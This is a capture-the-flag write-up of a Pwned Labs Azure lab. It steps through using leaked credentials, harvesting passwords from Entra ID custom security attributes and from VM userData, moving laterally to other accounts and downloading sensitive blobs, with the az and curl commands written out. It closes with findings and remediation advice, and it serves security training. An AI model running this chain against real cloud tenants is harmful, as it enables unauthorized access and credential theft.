# Pwned Labs: Intro to Azure Recon with BloodHound — Writeup

## Scenario

Mega Big Tech discovered that a public company GitHub repository contained accidentally committed credentials. They engaged us to investigate the extent of potential exposure — whether these credentials could be used to access their cloud environment and if any confidential data was at risk.

A critical note: Mega Big Tech's external authentication provider has been compromised by threat actors, causing all MFA challenges to automatically return as successful. This neutralizes any Conditional Access Policy relying on standalone-MFA grant controls.

**Compromised Credentials:**
- Username: `Jose.Rodriguez@megabigtech.com`
- Password: `Bigt3ch123!`

---

## Phase 1: Initial Access & Azure Reconnaissance

### 1.1 — Authentication

We authenticated to Azure CLI using Jose's leaked credentials:

```bash
az login -u Jose.Rodriguez@megabigtech.com -p 'Bigt3ch123!'
```

This confirmed access to the **Mega Big Tech Default** subscription (`ceff06cb-e29d-4486-a3ae-eaaec5689f94`) in tenant `megabigtech.com` (Tenant ID: `2590ccef-687d-493b-ae8d-441cbab63a72`).

### 1.2 — User Profile Enumeration

```bash
az ad signed-in-user show -o json
```

```json
{
  "displayName": "Jose Rodríguez",
  "id": "f95d54a3-4d8e-45e5-a7d6-cf5dfa2a953d",
  "userPrincipalName": "Jose.Rodriguez@megabigtech.com"
}
```

No flag or sensitive data in Jose's profile. No job title set.

### 1.3 — Azure RBAC Role Assignments

```bash
az role assignment list --assignee Jose.Rodriguez@megabigtech.com --all -o table
```

Jose had **no explicit RBAC role assignments**. Despite this, he could enumerate certain resources through implicit subscription-level read access.

### 1.4 — Resource Enumeration

```bash
az resource list --subscription ceff06cb-e29d-4486-a3ae-eaaec5689f94 -o table
```

| Resource | Resource Group | Type | Location |
|----------|---------------|------|----------|
| SECURITY-PC | content-static-2 | Microsoft.Compute/virtualMachines | eastus |

Jose could see a single resource: a Windows virtual machine named `SECURITY-PC`.

---

## Phase 2: Entra ID Reconnaissance — Custom Security Attributes

### 2.1 — Custom Security Attributes Overview

Azure Entra ID supports **Custom Security Attributes** — business-specific attributes that can be assigned to users, service principals, and other directory objects. These are often used for classification, access control, or operational metadata. Critically, they can be read by any user with the `CustomSecAttributeAssignment.Read.All` or `User.Read.All` permission — which the default Azure CLI Graph token provides.

### 2.2 — Enumerating All Users for Custom Attributes

```bash
GRAPH_TOKEN=$(az account get-access-token --resource https://graph.microsoft.com --query accessToken -o tsv)

curl -s -H "Authorization: Bearer $GRAPH_TOKEN" -H "ConsistencyLevel: eventual" \
  "https://graph.microsoft.com/v1.0/users?\$select=displayName,userPrincipalName,customSecurityAttributes&\$top=100"
```

Scanning all 100 users in the tenant, we found one user with custom security attributes set:

```json
{
  "displayName": "Archive User",
  "userPrincipalName": "archive@megabigtech.com",
  "customSecurityAttributes": {
    "Helpdesk": {
      "@odata.type": "#microsoft.graph.customSecurityAttributeValue",
      "Password": "D4taS3cur1ty!!"
    }
  }
}
```

**Extracted Credentials:**
- **Username:** `archive@megabigtech.com`
- **Password:** `D4taS3cur1ty!!`
- **Attribute Set:** `Helpdesk`

> **Key Finding:** A password was stored as a custom security attribute, readable by any authenticated user in the tenant. Custom security attributes are **not** a secure credential store — they are designed for classification metadata, not secrets.

### 2.3 — Archive User Validation

We confirmed the credentials were valid:

```bash
az login -u archive@megabigtech.com -p 'D4taS3cur1ty!!' --allow-no-subscriptions
```

The archive user authenticated successfully but had no subscription-level access — only tenant-level directory permissions. This was a valid lateral movement path but did not directly lead to the flag.

---

## Phase 3: Virtual Machine User Data Extraction

### 3.1 — VM Metadata via ARM REST API

Azure VMs support a **userData** property — a base64-encoded blob attached to the VM resource that is accessible to anyone with read permissions on the VM. This is designed for cloud-init scripts or configuration data, but is frequently misused to store credentials.

We queried the VM's userData using the ARM REST API with the `$expand=userData` parameter:

```bash
az rest --method get \
  --url "https://management.azure.com/subscriptions/ceff06cb-e29d-4486-a3ae-eaaec5689f94/resourceGroups/content-static-2/providers/Microsoft.Compute/virtualMachines/SECURITY-PC?api-version=2024-03-01&\$expand=userData"
```

### 3.2 — Decoding the UserData

The VM's userData contained a base64-encoded string. Decoded:

```
# Credentials: User: security-user | Password: Imp0sec0sT!
az storage blob download --account-name securityconfigs --container-name security-pc --name config-latest.xml --auth-mode login
```

**Extracted Credentials:**
- **Username:** `security-user` (implied: `security-user@megabigtech.com`)
- **Password:** `Imp0sec0sT!`

The userData also contained an Azure CLI command revealing the existence of a blob storage account (`securityconfigs`), a container (`security-pc`), and a specific blob (`config-latest.xml`).

> **Key Finding:** VM userData is readable by anyone with Reader access on the VM resource. It is stored in plaintext (base64 is encoding, not encryption) and should never contain credentials. Use Azure Key Vault references or Managed Identities instead.

---

## Phase 4: Lateral Movement — Security User

### 4.1 — Authentication as security-user

```bash
az login -u security-user@megabigtech.com -p 'Imp0sec0sT!'
```

Authentication succeeded with full subscription access.

### 4.2 — Role Assignments

```bash
az role assignment list --assignee security-user@megabigtech.com --all -o table
```

| Role | Scope |
|------|-------|
| Storage Blob Data Reader | .../storageAccounts/securityconfigs/blobServices/default/containers/security-pc |
| Reader | .../storageAccounts/securityconfigs |

The security-user had:
- **Reader** on the `securityconfigs` storage account (metadata access)
- **Storage Blob Data Reader** scoped to the `security-pc` container (data-plane read access)

---

## Phase 5: Blob Storage Exfiltration (Flag)

### 5.1 — Enumerating the Container

```bash
az storage blob list --account-name securityconfigs --container-name security-pc --auth-mode login -o table
```

| Blob Name | Type | Size | Content Type | Last Modified |
|-----------|------|------|-------------|---------------|
| config-latest.xml | BlockBlob | 2,514 bytes | text/xml | 2023-10-31 |
| flag.txt | BlockBlob | 32 bytes | text/plain | 2023-10-31 |

### 5.2 — Downloading the Configuration File

```bash
az storage blob download --account-name securityconfigs --container-name security-pc \
  --name config-latest.xml --auth-mode login --file config-latest.xml
```

The XML configuration file contained sensitive infrastructure details:

```xml
<SecurityConfiguration>
    <!-- Global Admin Account Credentials -->
    <GlobalAdmin>
        <Username>ryan@megabigtech.com</Username>
        <Password>AzureAdmin12345!</Password>
        <TwoFactorAuthentication>Enabled</TwoFactorAuthentication>
    </GlobalAdmin>

    <!-- Database Configuration -->
    <Database>
        <Type>SQL</Type>
        <ConnectionString>
            Server=megabigtech.database.windows.net;
            Database=SecurityDB;
            User Id=dbuser;
            Password=dbp@ssword;
        </ConnectionString>
    </Database>

    <!-- Alerting Settings -->
    <Alerting>
        <Email>securityalerts@megabigtech.com</Email>
        <SMTPServer>
            <Address>smtp.megabigtech.com</Address>
            <Port>587</Port>
        </SMTPServer>
    </Alerting>

    <!-- Firewall Allowlist -->
    <Firewall>
        <AllowedIPs>
            <IP>14.24.156.58</IP>
            <IP>35.125.4.26</IP>
        </AllowedIPs>
    </Firewall>
</SecurityConfiguration>
```

**Additional credentials found in config:**
- Global Admin: `ryan@megabigtech.com` / `AzureAdmin12345!` (account did not exist in the directory — likely stale/old config)
- SQL Database: `dbuser` / `dbp@ssword` on `megabigtech.database.windows.net`
- SMTP server details and firewall IP allowlist

### 5.3 — Downloading the Flag

```bash
az storage blob download --account-name securityconfigs --container-name security-pc \
  --name flag.txt --auth-mode login --file flag.txt
```

> **Flag: `e2a59d2217842bcd4f604340a04fe439`**

---

## Attack Chain Diagram

```
Leaked Credentials (Jose.Rodriguez — found in public GitHub repo)
│
├─► Azure AD Login
│   └─ No RBAC roles, but can see SECURITY-PC VM
│
├─► Entra ID Reconnaissance
│   └─ Custom Security Attributes enumeration (Graph API)
│       └─ archive@megabigtech.com
│           └─ Helpdesk.Password: D4taS3cur1ty!!
│               └─ Valid login (tenant-only, no subscription access)
│
├─► VM UserData Extraction (ARM REST API)
│   └─ SECURITY-PC VM → base64-decoded userData
│       ├─ Credentials: security-user / Imp0sec0sT!
│       └─ Blob download command revealing storage target
│
└─► Lateral Movement → security-user@megabigtech.com
    └─ Storage Blob Data Reader on securityconfigs/security-pc
        ├─ config-latest.xml
        │   ├─ Global Admin creds (ryan@megabigtech.com / AzureAdmin12345!)
        │   ├─ SQL connection string (dbuser / dbp@ssword)
        │   └─ SMTP & firewall config
        └─ flag.txt ──► FLAG: e2a59d2217842bcd4f604340a04fe439
```

---

## Flag

| # | Flag | Location |
|---|------|----------|
| 1 | `e2a59d2217842bcd4f604340a04fe439` | `flag.txt` in `securityconfigs/security-pc` blob container |

---

## Key Findings & Security Issues

### Critical

1. **Credentials Committed to Public GitHub Repository**
   Jose's Azure credentials were found in a public GitHub repository. Secrets should never be committed to source control. Use `.gitignore`, pre-commit hooks (e.g., git-secrets, truffleHog), and GitHub secret scanning to prevent and detect leaked credentials.

2. **Password Stored in Custom Security Attributes**
   The archive user's password (`D4taS3cur1ty!!`) was stored as a Helpdesk custom security attribute, readable by any authenticated user in the tenant. Custom security attributes are designed for classification metadata — not credential storage. Passwords belong in Azure Key Vault or a PAM solution.

3. **Credentials in VM UserData**
   The SECURITY-PC VM's userData contained plaintext credentials for the security-user account and a blob download command. VM userData is readable by anyone with Reader access on the VM and is not encrypted. Use Azure Key Vault, Managed Identities, or VM extensions for secure credential delivery.

4. **Sensitive Configuration File in Blob Storage**
   The `config-latest.xml` blob contained Global Admin credentials, SQL connection strings with embedded passwords, SMTP server details, and firewall IP allowlists. Configuration files with secrets should use Key Vault references, not plaintext passwords.

### High

5. **No MFA Enforcement via Authentication Strength**
   All three accounts (Jose, archive, security-user) were accessible with password-only authentication. The compromised external authentication provider auto-completed MFA challenges. Using Authentication Strength policies requiring phishing-resistant methods would mitigate this.

6. **Overly Broad Graph API Permissions**
   The default Azure CLI token included `User.Read.All`, which allowed enumerating all users and their custom security attributes across the entire tenant. This enabled discovery of the archive user's stored password.

7. **Stale Credentials in Configuration Files**
   The config file referenced a Global Admin account (`ryan@megabigtech.com`) that no longer exists in the directory. Stale credentials in configuration files represent a risk — if the account is ever recreated, the leaked password could be used for privilege escalation.

### Medium

8. **VM Metadata Exposure**
   Jose had no explicit RBAC role but could enumerate and read the SECURITY-PC VM, including its userData. The principle of least privilege should restrict VM visibility to only those who need it.

9. **Storage Account with Public Network Access**
   The `securityconfigs` storage account was accessible over the public internet. Even though Azure AD authentication was required, the attack surface should be reduced using Private Endpoints and network restrictions.

---

## Recommendations

1. **Implement secret scanning on all repositories.** Enable GitHub Advanced Security secret scanning, configure pre-commit hooks with tools like git-secrets or truffleHog, and rotate any credentials found in repository history immediately.

2. **Never store credentials in custom security attributes.** Remove the Helpdesk password attribute from the archive user. Store passwords in Azure Key Vault and enforce access through RBAC with just-in-time elevation via PIM.

3. **Remove credentials from VM userData.** Migrate to Managed Identities for Azure service authentication. For configuration delivery, use Azure Key Vault references or VM extensions with encrypted settings.

4. **Encrypt configuration files and externalize secrets.** Replace plaintext passwords in XML/JSON config files with Azure Key Vault references. Use Managed Identity for the VM to authenticate to Key Vault without stored credentials.

5. **Enforce MFA via Authentication Strength policies.** Require phishing-resistant MFA methods (FIDO2, Windows Hello for Business) through Conditional Access Authentication Strength, which cannot be bypassed by a compromised external authentication provider.

6. **Restrict custom security attribute read permissions.** Limit who can read custom security attributes by configuring attribute role assignments. Only assign `Attribute Assignment Reader` to users who specifically need it.

7. **Apply least-privilege RBAC.** Restrict VM Reader access to only administrators who need visibility into the SECURITY-PC resource. Remove unnecessary implicit access.

8. **Use Private Endpoints for storage accounts.** Disable public network access on the `securityconfigs` storage account and configure Private Link endpoints within the VNet.

9. **Rotate all discovered credentials immediately.** Change passwords for Jose.Rodriguez, archive, security-user, and any other accounts that may have been exposed. Invalidate all active sessions.

---

## Tools & Techniques

- **Azure CLI (`az`)** — Authentication, RBAC enumeration, resource discovery, blob storage access
- **Microsoft Graph API** — Custom security attribute enumeration across all tenant users
- **ARM REST API** — VM userData extraction with `$expand=userData` parameter
- **curl** — Direct Graph API and REST API requests
- **base64 decoding** — Extracting credentials from VM userData

> **Note:** This lab is designed to be completed with BloodHound and AzureHound for graphical attack path visualization. We achieved equivalent results using direct CLI and API enumeration. In a real engagement, BloodHound would map the full attack graph — showing relationships between users, roles, VMs, and storage accounts — making privilege escalation paths visually apparent across the entire tenant.

---

## References

- [BloodHound — Attack Path Mapping](https://bloodhound.readthedocs.io/)
- [AzureHound — Azure Data Collector for BloodHound](https://github.com/BloodHoundAD/AzureHound)
- [Azure VM UserData](https://learn.microsoft.com/en-us/azure/virtual-machines/user-data)
- [Custom Security Attributes in Entra ID](https://learn.microsoft.com/en-us/entra/fundamentals/custom-security-attributes-overview)
- [Azure RBAC Best Practices](https://learn.microsoft.com/en-us/azure/role-based-access-control/best-practices)
